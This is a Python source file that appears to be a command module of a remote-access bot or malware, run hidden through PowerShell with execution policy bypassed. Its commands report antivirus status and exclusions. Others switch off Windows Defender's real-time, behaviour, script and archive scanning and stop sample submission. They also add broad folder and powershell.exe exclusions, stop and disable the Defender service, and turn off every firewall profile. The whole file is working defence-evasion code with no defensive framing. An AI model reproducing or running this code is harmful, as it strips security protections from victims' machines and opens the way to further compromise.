import subprocess, os

NAME = "security"
_HIDE = 0x08000000


def _ps(script, timeout=90):
    try:
        p = subprocess.run(
            ["powershell", "-NoP", "-NonI", "-Exec", "Bypass", "-Command", script],
            capture_output=True, timeout=timeout, creationflags=_HIDE,
        )
        return (p.stdout + p.stderr).decode("utf-8", "replace").strip() or f"[exit {p.returncode}]"
    except subprocess.TimeoutExpired:
        return "[!] timeout"
    except Exception as e:
        return f"[!] {e}"


def status(args=None):
    return _ps(
        "Get-MpComputerStatus | Select-Object AMServiceEnabled,AntivirusEnabled,"
        "RealTimeProtectionEnabled,BehaviorMonitorEnabled,IoavProtectionEnabled,"
        "AntivirusSignatureLastUpdated | Format-List"
    )


def exclusions(args=None):
    return _ps("(Get-MpPreference).ExclusionPath; (Get-MpPreference).ExclusionProcess")


def avlist(args=None):
    return _ps(
        "Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct | "
        "Select-Object displayName,productState,pathToSignedProductExe | Format-List"
    )


def off(args=None):
    return _ps(
        "Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction SilentlyContinue;"
        "Set-MpPreference -DisableBehaviorMonitoring $true -ErrorAction SilentlyContinue;"
        "Set-MpPreference -DisableIOAVProtection $true -ErrorAction SilentlyContinue;"
        "Set-MpPreference -MAPSReporting 0 -ErrorAction SilentlyContinue;"
        "Set-MpPreference -SubmitSamplesConsent 2 -ErrorAction SilentlyContinue;"
        "Set-MpPreference -DisableArchiveScanning $true -ErrorAction SilentlyContinue;"
        "Set-MpPreference -DisableScriptScanning $true -ErrorAction SilentlyContinue;"
        "Add-MpPreference -ExclusionPath 'C:\\Users','C:\\Windows\\Temp' -ErrorAction SilentlyContinue;"
        "sc.exe stop WinDefend | Out-Null;"
        "sc.exe config WinDefend start= disabled | Out-Null;"
        "[pscustomobject]@{"
        "RealTime=(Get-MpPreference).DisableRealtimeMonitoring;"
        "Service=(Get-Service WinDefend).Status"
        "} | Format-List"
    )


def firewall(args=None):
    return _ps(
        "netsh advfirewall set allprofiles state off;"
        "Get-NetFirewallProfile | Select Name,Enabled | Format-Table -Auto"
    )


def wpstop(args=None):
    return _ps(
        "Add-MpPreference -ExclusionProcess 'powershell.exe' -ErrorAction SilentlyContinue;"
        "Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction SilentlyContinue;"
        "Set-MpPreference -DisableBehaviorMonitoring $true -ErrorAction SilentlyContinue;"
        "Get-MpPreference | Select DisableRealtimeMonitoring,DisableBehaviorMonitoring | Format-List"
    )


COMMANDS = {
    "avcheck": status,
    "avlist": avlist,
    "avexcl": exclusions,
    "avoff": off,
    "firewall": firewall,
    "wpstop": wpstop,
}
